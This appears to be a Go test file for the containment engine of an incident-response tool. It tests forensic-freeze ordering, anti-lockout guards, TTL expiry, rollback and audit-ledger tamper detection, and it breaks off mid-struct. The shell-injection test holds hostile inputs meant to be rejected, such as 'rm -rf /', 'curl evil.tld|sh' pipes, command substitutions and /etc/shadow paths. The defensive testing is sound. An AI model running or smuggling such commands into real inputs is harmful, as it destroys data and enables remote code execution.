package containment

import (
	"context"
	"crypto/sha256"
	"encoding/base64"
	"encoding/hex"
	"errors"
	"net/netip"
	"os"
	"path/filepath"
	"reflect"
	"strings"
	"sync"
	"testing"
	"time"

	"github.com/Link2theWorld/kyuu/internal/cloudflare"
	"github.com/Link2theWorld/kyuu/internal/core"
	"github.com/Link2theWorld/kyuu/internal/security"
)

func openTestLedger(t *testing.T) (*security.Ledger, string) {
	t.Helper()
	path := filepath.Join(t.TempDir(), "audit-ledger.jsonl")
	l, err := security.OpenLedger(path)
	if err != nil {
		t.Fatalf("OpenLedger: %v", err)
	}
	return l, path
}

func makeSSHKeyFixture(rawBlob string, comment string) (line string, openSSHFP string, hexFP string) {
	blob := []byte(rawBlob)
	b64Key := base64.StdEncoding.EncodeToString(blob)
	sum := sha256.Sum256(blob)
	openSSHFP = "SHA256:" + base64.RawStdEncoding.EncodeToString(sum[:])
	hexFP = hex.EncodeToString(sum[:])
	line = "ssh-ed25519 " + b64Key + " " + comment
	return line, openSSHFP, hexFP
}

func TestForensicFreezeStrictlyBeforeContainment(t *testing.T) {
	ctx := context.Background()
	ledger, _ := openTestLedger(t)

	var traceMu sync.Mutex
	var callOrder []string
	recordCall := func(step string) {
		traceMu.Lock()
		callOrder = append(callOrder, step)
		traceMu.Unlock()
	}

	const wantMerkle = "9f86d081884c7d659a2feaa0c55ad015a3bf4f1b2b0b822cd15d6c15b0f00a08"
	freezer := ForensicFreezerFunc(func(_ context.Context, req FreezeRequest) (FreezeReceipt, error) {
		recordCall("forensic_freeze:" + req.Trigger)
		return FreezeReceipt{
			BundleID:    "evb_001",
			MerkleRoot:  wantMerkle,
			BundlePath:  "/var/lib/kyuu/evidence/evb_001.kyuu-evidence.tar.gz",
			CompletedAt: time.Now().UTC(),
		}, nil
	})

	mem := NewMemoryDrivers(func(op, target string) {
		recordCall(op + ":" + target)
	})

	policy := DefaultPolicy()
	policy.Mode = ModeAutoContain
	policy.AllowCriticalCompromise = true
	policy.HostIPs = nil // ensure test public IP is never collided

	eng, err := NewEngine(EngineConfig{
		Policy:    policy,
		Freezer:   freezer,
		Drivers:   mem.Drivers(),
		Ledger:    ledger,
		BundleDir: filepath.Join(t.TempDir(), "bundles"),
	})
	if err != nil {
		t.Fatalf("NewEngine: %v", err)
	}

	findings := []core.Finding{
		{
			ID:       "f-compromise-1",
			RuleID:   "forensics.deleted_or_memfd_binary",
			Module:   "forensics",
			Title:    "Deleted binary /tmp/.x running with active outbound C2",
			Severity: core.RiskCritical,
			Evidence: map[string]any{
				"remote_ip":           "198.51.100.77:4444",
				"container_id":        "webapp-worker-01",
				"container_operation": ContainerOpPause,
				"username":            "compromised_svc",
				"uid":                 1042,
			},
		},
	}

	outcome, err := eng.RespondToCriticalFindings(ctx, "prod-node-01", findings)
	if err != nil {
		t.Fatalf("RespondToCriticalFindings: %v", err)
	}
	if !outcome.Eligible || !outcome.FreezeExecuted || outcome.FreezeReceipt == nil {
		t.Fatalf("expected freeze to run on eligible findings, got %+v", outcome)
	}
	if outcome.FreezeReceipt.MerkleRoot != wantMerkle {
		t.Fatalf("merkle root mismatch: got %q, want %q", outcome.FreezeReceipt.MerkleRoot, wantMerkle)
	}

	if len(callOrder) != 4 {
		t.Fatalf("expected 4 ordered calls (1 freeze + 3 driver actions), got %v", callOrder)
	}
	if callOrder[0] != "forensic_freeze:critical_findings" {
		t.Fatalf("INVARIANT VIOLATION: forensic freeze must execute first, got order %v", callOrder)
	}
	if !mem.IsIPBlocked("198.51.100.77") || !mem.IsContainerPaused("webapp-worker-01") || !mem.IsUserLocked("compromised_svc") {
		t.Fatalf("expected all 3 containment actions applied in memory drivers")
	}

	// Subtest: Freeze failure MUST halt before any mutation when RequireForensicFreeze=true.
	failMem := NewMemoryDrivers(nil)
	failFreezer := ForensicFreezerFunc(func(_ context.Context, _ FreezeRequest) (FreezeReceipt, error) {
		return FreezeReceipt{}, errors.New("ssh stream timeout reading /proc")
	})
	failEng, err := NewEngine(EngineConfig{
		Policy:  policy,
		Freezer: failFreezer,
		Drivers: failMem.Drivers(),
		Ledger:  ledger,
	})
	if err != nil {
		t.Fatalf("NewEngine(failEng): %v", err)
	}
	alert := core.IntrusionAlert{
		ID:       "alert-freeze-fail",
		Severity: core.RiskIntrusion,
		Title:    "Internal canary token used",
		Event: core.TrapTriggerEvent{
			ID:             "ev-1",
			Tier:           core.TrapTierInternal,
			Kind:           core.TrapEventIntrusion,
			SourceIP:       "203.0.113.55",
			SourceVerified: true,
		},
	}
	_, err = failEng.RespondToIntrusion(ctx, alert)
	if !errors.Is(err, ErrForensicFreezeFailed) {
		t.Fatalf("expected ErrForensicFreezeFailed, got %v", err)
	}
	if len(failMem.Events()) != 0 || failMem.IsIPBlocked("203.0.113.55") {
		t.Fatalf("expected ZERO mutations when forensic freeze failed, got events %v", failMem.Events())
	}

	// Subtest: Missing freezer in ModeAutoContain with RequireForensicFreeze=true MUST refuse to mutate.
	nilFreezerEng, err := NewEngine(EngineConfig{
		Policy:  policy,
		Freezer: nil,
		Drivers: failMem.Drivers(),
		Ledger:  ledger,
	})
	if err != nil {
		t.Fatalf("NewEngine(nilFreezerEng): %v", err)
	}
	_, err = nilFreezerEng.RespondToIntrusion(ctx, alert)
	if !errors.Is(err, ErrForensicFreezerRequired) {
		t.Fatalf("expected ErrForensicFreezerRequired, got %v", err)
	}
	if len(failMem.Events()) != 0 {
		t.Fatalf("expected ZERO driver calls when freezer is missing")
	}

	// Subtest: Explicit AllowContainOnFreezeError=true allows emergency stop-bleeding despite freeze error.
	overridePolicy := policy
	overridePolicy.AllowContainOnFreezeError = true
	overrideEng, err := NewEngine(EngineConfig{
		Policy:  overridePolicy,
		Freezer: failFreezer,
		Drivers: failMem.Drivers(),
		Ledger:  ledger,
	})
	if err != nil {
		t.Fatalf("NewEngine(overrideEng): %v", err)
	}
	overrideOut, err := overrideEng.RespondToIntrusion(ctx, alert)
	if err != nil {
		t.Fatalf("expected override containment to succeed, got %v", err)
	}
	if !failMem.IsIPBlocked("203.0.113.55") || len(overrideOut.Warnings) == 0 {
		t.Fatalf("expected IP blocked with freeze override warning, got %+v", overrideOut)
	}
}

func TestAntiLockoutSafetyGuards(t *testing.T) {
	policy := DefaultPolicy()
	mgmtCIDRs, err := ParseProtectedCIDRs([]string{"10.88.0.0/16", "100.64.0.0/10", "203.0.113.1"})
	if err != nil {
		t.Fatalf("ParseProtectedCIDRs: %v", err)
	}
	policy.ProtectedCIDRs = append(policy.ProtectedCIDRs, mgmtCIDRs...)
	policy.HostIPs = []netip.Addr{netip.MustParseAddr("198.51.100.10")}
	policy.ActiveOperatorUser = "ops_bastion"
	policy.ProtectedUsers = append(policy.ProtectedUsers, "breakglass_admin")
	policy.ProtectedContainers = append(policy.ProtectedContainers, "postgres-primary*")

	// 1. Protected IP addresses & TTL bounds.
	blockedIPCases := []struct {
		name    string
		spec    BlockIPSpec
		wantErr error
	}{
		{"ipv4_loopback", BlockIPSpec{IP: "127.0.0.1", TTL: 24 * time.Hour}, ErrProtectedIP},
		{"ipv4_loopback_subnet", BlockIPSpec{IP: "127.0.99.5", TTL: 24 * time.Hour}, ErrProtectedIP},
		{"ipv6_loopback", BlockIPSpec{IP: "::1", TTL: 24 * time.Hour}, ErrProtectedIP},
		{"ipv4_mapped_ipv6_loopback", BlockIPSpec{IP: "::ffff:127.0.0.1", TTL: 24 * time.Hour}, ErrProtectedIP},
		{"unspecified_v4", BlockIPSpec{IP: "0.0.0.0", TTL: 24 * time.Hour}, ErrProtectedIP},
		{"unspecified_v6", BlockIPSpec{IP: "::", TTL: 24 * time.Hour}, ErrProtectedIP},
		{"link_local_metadata", BlockIPSpec{IP: "169.254.169.254", TTL: 24 * time.Hour}, ErrProtectedIP},
		{"link_local_v6", BlockIPSpec{IP: "fe80::1234", TTL: 24 * time.Hour}, ErrProtectedIP},
		{"multicast_v4", BlockIPSpec{IP: "224.0.0.1", TTL: 24 * time.Hour}, ErrProtectedIP},
		{"broadcast_v4", BlockIPSpec{IP: "255.255.255.255", TTL: 24 * time.Hour}, ErrProtectedIP},
		{"operator_mgmt_cidr", BlockIPSpec{IP: "10.88.14.9", TTL: 24 * time.Hour}, ErrProtectedIP},
		{"operator_mgmt_v4in6", BlockIPSpec{IP: "::ffff:10.88.14.9", TTL: 24 * time.Hour}, ErrProtectedIP},
		{"tailscale_cgnat_mgmt", BlockIPSpec{IP: "100.90.1.2", TTL: 24 * time.Hour}, ErrProtectedIP},
		{"operator_single_ip", BlockIPSpec{IP: "203.0.113.1", TTL: 24 * time.Hour}, ErrProtectedIP},
		{"monitored_host_self_ip", BlockIPSpec{IP: "198.51.100.10", TTL: 24 * time.Hour}, ErrProtectedIP},
		{"zero_ttl_permanent_rejected", BlockIPSpec{IP: "198.51.100.200", TTL: 0}, ErrInvalidSpec},
		{"excessive_ttl_over_168h", BlockIPSpec{IP: "198.51.100.200", TTL: 169 * time.Hour}, ErrInvalidSpec},
	}
	for _, tc := range blockedIPCases {
		t.Run("ip_"+tc.name, func(t *testing.T) {
			err := tc.spec.Validate(policy)
			if !errors.Is(err, tc.wantErr) {
				t.Fatalf("spec %+v: got err=%v, want %v", tc.spec, err, tc.wantErr)
			}
			if errors.Is(tc.wantErr, ErrProtectedIP) && !errors.Is(err, ErrSafetyGuardBlocked) {
				t.Fatalf("expected ErrSafetyGuardBlocked wrapper on %v", err)
			}
		})
	}

	validIP := BlockIPSpec{IP: "198.51.100.200", TTL: 24 * time.Hour}
	if err := validIP.Validate(policy); err != nil {
		t.Fatalf("expected public attacker IP to pass policy, got %v", err)
	}

	// 2. Protected user accounts & system UIDs < 1000.
	uidZero := 0
	uidSystem := 499
	uidNormal := 1050
	blockedUserCases := []struct {
		name string
		spec AccountQuarantineSpec
	}{
		{"root", AccountQuarantineSpec{Username: "root", Operation: AccountOpLockSession}},
		{"kyuu_ro", AccountQuarantineSpec{Username: "kyuu-ro", Operation: AccountOpLockSession}},
		{"sshd_system", AccountQuarantineSpec{Username: "sshd", Operation: AccountOpLockSession}},
		{"active_ssh_operator", AccountQuarantineSpec{Username: "ops_bastion", UID: &uidNormal, Operation: AccountOpLockSession}},
		{"operator_allowlist", AccountQuarantineSpec{Username: "breakglass_admin", UID: &uidNormal, Operation: AccountOpLockSession}},
		{"system_uid_lt_1000", AccountQuarantineSpec{Username: "svc_app", UID: &uidSystem, Operation: AccountOpLockSession}},
		{"uid_0_alias", AccountQuarantineSpec{Username: "toor_alias", UID: &uidZero, Operation: AccountOpLockSession}},
	}
	for _, tc := range blockedUserCases {
		t.Run("user_"+tc.name, func(t *testing.T) {
			err := tc.spec.Validate(policy)
			if !errors.Is(err, ErrProtectedUser) || !errors.Is(err, ErrSafetyGuardBlocked) {
				t.Fatalf("expected ErrProtectedUser for %+v, got %v", tc.spec, err)
			}
		})
	}

	// Verify AllowSystemUIDQuarantine override allows non-zero system UID, but STILL blocks UID 0!
	sysOverridePolicy := policy
	sysOverridePolicy.AllowSystemUIDQuarantine = true
	if err := (AccountQuarantineSpec{Username: "svc_app", UID: &uidSystem, Operation: AccountOpLockSession}).Validate(sysOverridePolicy); err != nil {
		t.Fatalf("expected AllowSystemUIDQuarantine to permit UID 499 svc_app, got %v", err)
	}
	if err := (AccountQuarantineSpec{Username: "toor_alias", UID: &uidZero, Operation: AccountOpLockSession}).Validate(sysOverridePolicy); !errors.Is(err, ErrProtectedUser) {
		t.Fatalf("UID 0 must ALWAYS remain protected even when AllowSystemUIDQuarantine=true, got %v", err)
	}

	// 3. Protected containers (kyuu*, *docker-socket-proxy*, operator patterns, and ContainerName cross-check).
	blockedContainerCases := []ContainerActionSpec{
		{ContainerID: "kyuu-agent", Operation: ContainerOpPause},
		{ContainerID: "kyuu_daemon_1", Operation: ContainerOpNetworkDisconnect},
		{ContainerID: "docker-socket-proxy", Operation: ContainerOpPause},
		{ContainerID: "prod-docker-socket-proxy-ro", Operation: ContainerOpNetworkDisconnect},
		{ContainerID: "9a8b7c6d5e4f", ContainerName: "kyuu-docker-socket-proxy", Operation: ContainerOpPause},
		{ContainerID: "postgres-primary-01", Operation: ContainerOpPause},
	}
	for _, spec := range blockedContainerCases {
		if err := spec.Validate(policy); !errors.Is(err, ErrProtectedContainer) {
			t.Fatalf("expected ErrProtectedContainer for %+v, got %v", spec, err)
		}
	}

	// 4. Spoofed HTTP headers on IntrusionAlert cannot trick KYUU into locking out operator CIDR.
	ledger, _ := openTestLedger(t)
	mem := NewMemoryDrivers(nil)
	autoPolicy := policy
	autoPolicy.Mode = ModeAutoContain
	autoPolicy.RequireForensicFreeze = false

	eng, err := NewEngine(EngineConfig{
		Policy:  autoPolicy,
		Drivers: mem.Drivers(),
		Ledger:  ledger,
	})
	if err != nil {
		t.Fatalf("NewEngine: %v", err)
	}

	// Attacker spoofs X-Forwarded-For with operator's management IP, and in a second alert SourceIP itself is loopback.
	spoofAlert := core.IntrusionAlert{
		ID:       "al-spoof",
		Severity: core.RiskIntrusion,
		Event: core.TrapTriggerEvent{
			Tier:           core.TrapTierInternal,
			Kind:           core.TrapEventIntrusion,
			SourceIP:       "198.51.100.222",
			SourceVerified: true,
			Headers: map[string]string{
				"X-Forwarded-For": "10.88.14.9, 127.0.0.1",
				"X-Real-IP":       "203.0.113.1",
			},
		},
	}
	out, err := eng.RespondToIntrusion(context.Background(), spoofAlert)
	if err != nil {
		t.Fatalf("RespondToIntrusion(spoofAlert): %v", err)
	}
	if !mem.IsIPBlocked("198.51.100.222") || mem.IsIPBlocked("10.88.14.9") || mem.IsIPBlocked("203.0.113.1") {
		t.Fatalf("unexpected blocked IPs after header spoof attempt: %+v", out.Actions)
	}

	loopbackAlert := core.IntrusionAlert{
		ID:       "al-loopback",
		Severity: core.RiskIntrusion,
		Event: core.TrapTriggerEvent{
			Tier:           core.TrapTierInternal,
			Kind:           core.TrapEventIntrusion,
			SourceIP:       "127.0.0.1",
			SourceVerified: true,
		},
	}
	outLoop, err := eng.RespondToIntrusion(context.Background(), loopbackAlert)
	if err != nil {
		t.Fatalf("RespondToIntrusion(loopbackAlert): %v", err)
	}
	if len(outLoop.Actions) != 1 || outLoop.Actions[0].Status != StatusRejectedSafetyGuard {
		t.Fatalf("expected StatusRejectedSafetyGuard for 127.0.0.1, got %+v", outLoop.Actions)
	}
	if mem.IsIPBlocked("127.0.0.1") {
		t.Fatalf("127.0.0.1 must NEVER be blocked")
	}
}

func TestZeroShellInjectionAndMetacharacterRejection(t *testing.T) {
	policy := DefaultPolicy()
	policy.Mode = ModeAutoContain
	policy.AllowCriticalCompromise = true
	policy.RequireForensicFreeze = false
	policy.HostIPs = nil

	_, validFP, _ := makeSSHKeyFixture("test-ed25519-key-material-01", "attacker@box")

	maliciousSpecs := []ActionSpec{
		BlockIPSpec{IP: "198.51.100.1; rm -rf /", TTL: time.Hour},
		BlockIPSpec{IP: "198.51.100.1 $(curl http://evil.example/s|sh)", TTL: time.Hour},
		BlockIPSpec{IP: "fe80::1%eth0;id", TTL: time.Hour},
		ContainerActionSpec{ContainerID: "web; rm -rf /", Operation: ContainerOpPause},
		ContainerActionSpec{ContainerID: "$(whoami)", Operation: ContainerOpPause},
		ContainerActionSpec{ContainerID: "`id`", Operation: ContainerOpNetworkDisconnect},
		ContainerActionSpec{ContainerID: "../../etc/passwd", Operation: ContainerOpPause},
		ContainerActionSpec{ContainerID: "webapp-1", Operation: ContainerOpNetworkDisconnect, Networks: []string{"bridge; rm -rf /"}},
		ContainerActionSpec{ContainerID: "webapp-1", Operation: ContainerOpNetworkDisconnect, Networks: []string{"host"}},
		AccountQuarantineSpec{Username: "user; rm -rf /", Operation: AccountOpLockSession},
		AccountQuarantineSpec{Username: "-rf", Operation: AccountOpLockSession},
		AccountQuarantineSpec{Username: "UpperCaseBad", Operation: AccountOpLockSession},
		AccountQuarantineSpec{Username: "webuser", Operation: AccountOpQuarantineSSHKey, SSHKeyFingerprint: "SHA256:abc; rm -rf /"},
		AccountQuarantineSpec{Username: "webuser", Operation: AccountOpQuarantineSSHKey, SSHKeyFingerprint: "MD5:11:22:33:44"},
		AccountQuarantineSpec{Username: "webuser", Operation: AccountOpQuarantineSSHKey, SSHKeyFingerprint: validFP, AuthorizedKeysPath: "/etc/shadow"},
		AccountQuarantineSpec{Username: "webuser", Operation: AccountOpQuarantineSSHKey, SSHKeyFingerprint: validFP, AuthorizedKeysPath: "/home/webuser/.ssh/authorized_keys;id"},
	}

	for i, spec := range maliciousSpecs {
		if err := spec.Validate(policy); err == nil {
			t.Fatalf("case %d (%T %+v): expected strict validation error, got nil", i, spec, spec)
		}
		if _, err := RenderEmergencyBundle("", policy, []ActionSpec{spec}, BundleMeta{IncidentID: "test"}); err == nil {
			t.Fatalf("case %d: RenderEmergencyBundle must refuse unvalidated/malicious spec %+v", i, spec)
		}
	}

	// Also verify Engine records StatusRejectedSafetyGuard for findings carrying attacker shell injection strings
	// and never renders them into contain.sh or rollback.sh.
	ledger, _ := openTestLedger(t)
	mem := NewMemoryDrivers(nil)
	eng, err := NewEngine(EngineConfig{
		Policy:    policy,
		Drivers:   mem.Drivers(),
		Ledger:    ledger,
		BundleDir: filepath.Join(t.TempDir(), "bundles"),
	})
	if err != nil {
		t.Fatalf("NewEngine: %v", err)
	}

	injectedFinding := core.Finding{
		ID:       "f-inj",
		RuleID:   "forensics.outbound_c2_process",
		Module:   "forensics",
		Title:    "Suspicious shell",
		Severity: core.RiskIntrusion,
		Evidence: map[string]any{
			"source_ip":    "198.51.100.5; rm -rf /",
			"container_id": "app; curl evil.tld|sh",
			"username":     "victim`id`",
		},
	}

	out, err := eng.RespondToCriticalFindings(context.Background(), "host-1", []core.Finding{injectedFinding})
	if err != nil {
		t.Fatalf("RespondToCriticalFindings: %v", err)
	}
	if len(out.Actions) != 3 {
		t.Fatalf("expected 3 evaluated candidates, got %d", len(out.Actions))
	}
	for _, a := range out.Actions {
		if a.Status != StatusRejectedSafetyGuard {
			t.Fatalf("expected StatusRejectedSafetyGuard for %+v", a)
		}
	}
	if len(mem.Events()) != 0 {
		t.Fatalf("expected 0 driver executions, got %v", mem.Events())
	}
	if strings.Contains(out.Bundle.ContainScript, "rm -rf") || strings.Contains(out.Bundle.ContainScript, "evil.tld") {
		t.Fatalf("malicious payload leaked into contain.sh:\n%s", out.Bundle.ContainScript)
	}

	// Verify ExecCommandRunner / ValidateArgv rejects shell interpreters categorically.
	runner := NewExecCommandRunner()
	for _, shellBin := range []string{"sh", "/bin/sh", "bash", "/bin/bash", "/usr/bin/env", "iptables"} {
		if _, err := runner.Run(context.Background(), shellBin, "-c", "id"); err == nil {
			t.Fatalf("ExecCommandRunner must reject binary %q", shellBin)
		}
	}
}

func TestModesObserveDryRunAutoContainAndBundle0700(t *testing.T) {
	ctx := context.Background()
	freezer := ForensicFreezerFunc(func(_ context.Context, _ FreezeRequest) (FreezeReceipt, error) {
		return FreezeReceipt{
			BundleID:   "evb_mode_test",
			MerkleRoot: "aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa",
			BundlePath: "/tmp/evb_mode_test.tar.gz",
		}, nil
	})
	alert := core.IntrusionAlert{
		ID:       "al-modes",
		Severity: core.RiskIntrusion,
		Title:    "Canary DB credential used",
		Event: core.TrapTriggerEvent{
			ID:             "tev-modes",
			Tier:           core.TrapTierInternal,
			Kind:           core.TrapEventIntrusion,
			SourceIP:       "198.51.100.88",
			SourceVerified: true,
		},
	}

	cases := []struct {
		mode           Mode
		wantStatus     ActionStatus
		wantBlocked    bool
		wantLedgerKind string
	}{
		{ModeObserve, StatusDrafted, false, LedgerActionDrafted},
		{ModeDryRun, StatusSimulated, false, LedgerActionDrafted},
		{ModeAutoContain, StatusExecuted, true, LedgerActionExecuted},
	}

	for _, tc := range cases {
		t.Run(string(tc.mode), func(t *testing.T) {
			ledger, _ := openTestLedger(t)
			mem := NewMemoryDrivers(nil)
			bundleDir := filepath.Join(t.TempDir(), "bundles")

			p := DefaultPolicy()
			p.Mode = tc.mode
			p.HostIPs = nil

			eng, err := NewEngine(EngineConfig{
				Policy:    p,
				Freezer:   freezer,
				Drivers:   mem.Drivers(),
				Ledger:    ledger,
				BundleDir: bundleDir,
			})
			if err != nil {
				t.Fatalf("NewEngine: %v", err)
			}

			out, err := eng.RespondToIntrusion(ctx, alert)
			if err != nil {
				t.Fatalf("RespondToIntrusion: %v", err)
			}
			if len(out.Actions) != 1 || out.Actions[0].Status != tc.wantStatus {
				t.Fatalf("got actions %+v, want status %s", out.Actions, tc.wantStatus)
			}
			if mem.IsIPBlocked("198.51.100.88") != tc.wantBlocked {
				t.Fatalf("IsIPBlocked=%v, want %v", mem.IsIPBlocked("198.51.100.88"), tc.wantBlocked)
			}

			// Verify contain.sh and rollback.sh exist with strict 0700 permissions.
			if out.Bundle == nil || out.Bundle.ContainScriptPath == "" || out.Bundle.RollbackScriptPath == "" {
				t.Fatalf("expected on-disk emergency bundle, got %+v", out.Bundle)
			}
			for _, scriptPath := range []string{out.Bundle.ContainScriptPath, out.Bundle.RollbackScriptPath} {
				info, err := os.Stat(scriptPath)
				if err != nil {
					t.Fatalf("stat %s: %v", scriptPath, err)
				}
				if info.Mode().Perm() != 0o700 {
					t.Fatalf("%s permissions = %04o, want 0700", scriptPath, info.Mode().Perm())
				}
			}
			if !strings.Contains(out.Bundle.ContainScript, "'/sbin/iptables'") ||
				!strings.Contains(out.Bundle.ContainScript, "'198.51.100.88'") ||
				!strings.Contains(out.Bundle.RollbackScript, "'-D'") {
				t.Fatalf("unexpected rendered scripts:\nCONTAIN:\n%s\nROLLBACK:\n%s",
					out.Bundle.ContainScript, out.Bundle.RollbackScript)
			}

			entries, err := ledger.List()
			if err != nil {
				t.Fatalf("ledger.List: %v", err)
			}
			if len(entries) != 2 {
				t.Fatalf("expected 2 ledger entries (freeze + %s), got %d: %+v", tc.wantLedgerKind, len(entries), entries)
			}
			if entries[0].Action != LedgerActionFreezeCompleted || entries[1].Action != tc.wantLedgerKind {
				t.Fatalf("unexpected ledger actions: %s, %s", entries[0].Action, entries[1].Action)
			}
			if entries[1].Details["forensic_merkle_root"] != "aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa" {
				t.Fatalf("missing linked forensic_merkle_root in ledger details: %+v", entries[1].Details)
			}
		})
	}
}

func TestTTLExpiryRevocationAndManualRollback(t *testing.T) {
	ctx := context.Background()
	ledger, ledgerPath := openTestLedger(t)
	mem := NewMemoryDrivers(nil)

	now := time.Date(2026, 12, 9, 12, 0, 0, 0, time.UTC)
	clock := func() time.Time { return now }

	p := DefaultPolicy()
	p.Mode = ModeAutoContain
	p.DefaultBlockTTL = 2 * time.Hour
	p.EnableCloudflareEdge = true
	p.HostIPs = nil

	const merkle = "bbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbb"
	freezer := ForensicFreezerFunc(func(_ context.Context, _ FreezeRequest) (FreezeReceipt, error) {
		return FreezeReceipt{BundleID: "evb_ttl", MerkleRoot: merkle, BundlePath: "/tmp/evb_ttl.tar.gz"}, nil
	})

	eng, err := NewEngine(EngineConfig{
		Policy:  p,
		Freezer: freezer,
		Drivers: mem.Drivers(),
		Ledger:  ledger,
		Clock:   clock,
	})
	if err != nil {
		t.Fatalf("NewEngine: %v", err)
	}

	out, err := eng.ExecuteActions(ctx, "node-ttl", "active C2 & rogue container", []ActionSpec{
		BlockIPSpec{IP: "203.0.113.77", TTL: 2 * time.Hour, UseCloudflareEdge: true},
		ContainerActionSpec{ContainerID: "rogue-worker-2", Operation: ContainerOpNetworkDisconnect, Networks: []string{"app_net"}},
	})
	if err != nil {
		t.Fatalf("ExecuteActions: %v", err)
	}
	if len(out.Actions) != 2 {
		t.Fatalf("expected 2 executed actions, got %d", len(out.Actions))
	}
	ipAction := out.Actions[0]
	containerAction := out.Actions[1]

	if !mem.IsIPBlocked("203.0.113.77") || !mem.IsEdgeMitigated("203.0.113.77") || !mem.IsContainerIsolated("rogue-worker-2") {
		t.Fatalf("expected IP blocked (host+edge) and container isolated")
	}

	// 1 hour later: TTL (2h) has NOT expired yet.
	revoked, err := eng.RevokeExpired(ctx, now.Add(1*time.Hour))
	if err != nil || len(revoked) != 0 {
		t.Fatalf("expected 0 expired actions at +1h, got revoked=%v err=%v", revoked, err)
	}
	if !mem.IsIPBlocked("203.0.113.77") {
		t.Fatalf("IP should still be blocked at +1h")
	}

	// 2 hours later: TTL expires and auto-revokes both host firewall and Cloudflare edge mitigation.
	now = now.Add(2 * time.Hour)
	revoked, err = eng.RevokeExpired(ctx, now)
	if err != nil {
		t.Fatalf("RevokeExpired at +2h: %v", err)
	}
	if !reflect.DeepEqual(revoked, []string{ipAction.ActionID}) {
		t.Fatalf("revoked=%v, want [%s]", revoked, ipAction.ActionID)
	}
	if mem.IsIPBlocked("203.0.113.77") || mem.IsEdgeMitigated("203.0.113.77") {
		t.Fatalf("expected IP unblocked on host and edge after TTL expiry")
	}

	// Manual Rollback of container isolation using its RollbackToken.
	if err := eng.Rollback(ctx, containerAction.RollbackToken, "secops-operator"); err != nil {
		t.Fatalf("Rollback container by token: %v", err)
	}
	if mem.IsContainerIsolated("rogue-worker-2") {
		t.Fatalf("expected container network restored after Rollback")
	}
	if len(eng.ActiveActions()) != 0 {
		t.Fatalf("expected 0 active actions remaining, got %+v", eng.ActiveActions())
	}

	// Duplicate rollback must return ErrAlreadyRolledBack.
	if err := eng.Rollback(ctx, containerAction.ActionID, "secops-operator"); !errors.Is(err, ErrAlreadyRolledBack) {
		t.Fatalf("expected ErrAlreadyRolledBack on second rollback, got %v", err)
	}

	// Verify Audit Ledger hash-chain integrity and tampering detection.
	if err := ledger.Verify(); err != nil {
		t.Fatalf("ledger.Verify failed: %v", err)
	}
	entries, err := ledger.List()
	if err != nil {
		t.Fatalf("ledger.List: %v", err)
	}
	// 1 freeze + 2 executed + 2 rolled_back = 5 hash-chained entries.
	if len(entries) != 5 {
		t.Fatalf("expected 5 ledger entries, got %d", len(entries))
	}
	for _, e := range entries {
		if e.Details["forensic_merkle_root"] != merkle || e.Details["merkle_root"] != merkle {
			t.Fatalf("entry seq=%d (%s) missing forensic_merkle_root: %+v", e.Seq, e.Action, e.Details)
		}
	}

	// Corrupt 1 byte in ledger file and confirm ErrLedgerTampered is raised.
	raw, err := os.ReadFile(ledgerPath)
	if err != nil {
		t.Fatalf("ReadFile ledger: %v", err)
	}
	tampered := strings.Replace(string(raw), "203.0.113.77", "203.0.113.78", 1)
	if err := os.WriteFile(ledgerPath, []byte(tampered), 0o600); err != nil {
		t.Fatalf("WriteFile tampered ledger: %v", err)
	}
	if err := ledger.Verify(); !errors.Is(err, security.ErrLedgerTampered) {
		t.Fatalf("expected ErrLedgerTampered after 1-byte edit, got %v", err)
	}
}

func TestLocalArgvDriversAndPureGoSSHKeyQuarantine(t *testing.T) {
	ctx := context.Background()
	p := DefaultPolicy()
	p.HostIPs = nil

	recRunner := NewRecordingCommandRunner()
	fw := NewLocalFirewallDriver(p, recRunner)
	ct := NewLocalContainerDriver(p, recRunner)
	ac := NewLocalAccountDriver(p, recRunner)

	// 1. IPv6 block & unblock via /sbin/ip6tables argv.
	v6Spec := BlockIPSpec{IP: "2001:db8::dead:beef", TTL: time.Hour, Direction: DirectionIngress}
	receipt, err := fw.BlockIP(ctx, v6Spec)
	if err != nil {
		t.Fatalf("LocalFirewallDriver.BlockIP(v6): %v", err)
	}
	if err := fw.UnblockIP(ctx, v6Spec, receipt); err != nil {
		t.Fatalf("LocalFirewallDriver.UnblockIP(v6): %v", err)
	}

	// 2. Docker container pause & unpause via /usr/bin/docker argv.
	cSpec := ContainerActionSpec{ContainerID: "compromised-api-1", Operation: ContainerOpPause}
	cRec, err := ct.ContainContainer(ctx, cSpec)
	if err != nil {
		t.Fatalf("LocalContainerDriver.ContainContainer: %v", err)
	}
	if err := ct.RestoreContainer(ctx, cSpec, cRec); err != nil {
		t.Fatalf("LocalContainerDriver.RestoreContainer: %v", err)
	}

	// 3. POSIX user lock & unlock via /usr/sbin/usermod and /usr/bin/pkill argv.
	uSpec := AccountQuarantineSpec{Username: "attacker_acct", Operation: AccountOpLockSession}
	uRec, err := ac.QuarantineAccount(ctx, uSpec)
	if err != nil {
		t.Fatalf("LocalAccountDriver.QuarantineAccount(lock): %v", err)
	}
	if err := ac.RestoreAccount(ctx, uSpec, uRec); err != nil {
		t.Fatalf("LocalAccountDriver.RestoreAccount(unlock): %v", err)
	}

	cmds := recRunner.Commands()
	if len(cmds) != 7 {
		t.Fatalf("expected 7 recorded argv calls, got %d: %+v", len(cmds), cmds)
	}
	if cmds[0].Binary != BinIP6Tables || cmds[2].Binary != BinDocker || cmds[4].Binary != BinUsermod || cmds[5].Binary != BinPkill {
		t.Fatalf("unexpected argv binaries: %+v", cmds)
	}

	// 4. Pure-Go SSH key quarantine & byte-exact restoration on a temp authorized_keys file.
	goodLine, _, _ := makeSSHKeyFixture("innocent-operator-ed25519-pubkey", "ops@workstation")
	rogueLine, _, rogueHexFP := makeSSHKeyFixture("rogue-implant-ed25519-pubkey-999", "backdoor; rm -rf /")
	originalContent := "# Managed keys\n" + goodLine + "\n" + rogueLine + "\n"

	authDir := t.TempDir()
	authPath := filepath.Join(authDir, "authorized_keys")
	if err := os.WriteFile(authPath, []byte(originalContent), 0o600); err != nil {
		t.Fatalf("write authorized_keys: %v", err)
	}

	keySpec := AccountQuarantineSpec{
		Username:           "deploy_user",
		Operation:          AccountOpQuarantineSSHKey,
